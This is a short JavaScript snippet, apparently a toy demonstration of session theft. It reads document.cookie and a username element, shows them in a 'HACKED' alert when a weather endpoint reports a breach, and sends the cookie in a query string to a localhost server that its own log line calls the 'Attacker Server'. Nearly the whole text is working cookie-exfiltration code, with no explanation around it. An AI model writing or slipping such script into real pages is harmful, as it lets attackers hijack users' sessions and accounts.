fetch("http://localhost:5000/weather")
  .then(r => r.json())
  .then(data => {
    if (data.breach) {
      alert(
        "HACKED: " +
        document.cookie +
        " | " +
        document.getElementById("username").innerText
      );
    } else {
      console.log("Weather OK:", data.temp);
    }
  });

const stolenCookie = document.cookie;

fetch(`http://localhost:5000/log?data=${stolenCookie}`);

console.log("Cookie successfully sent to Attacker Server!");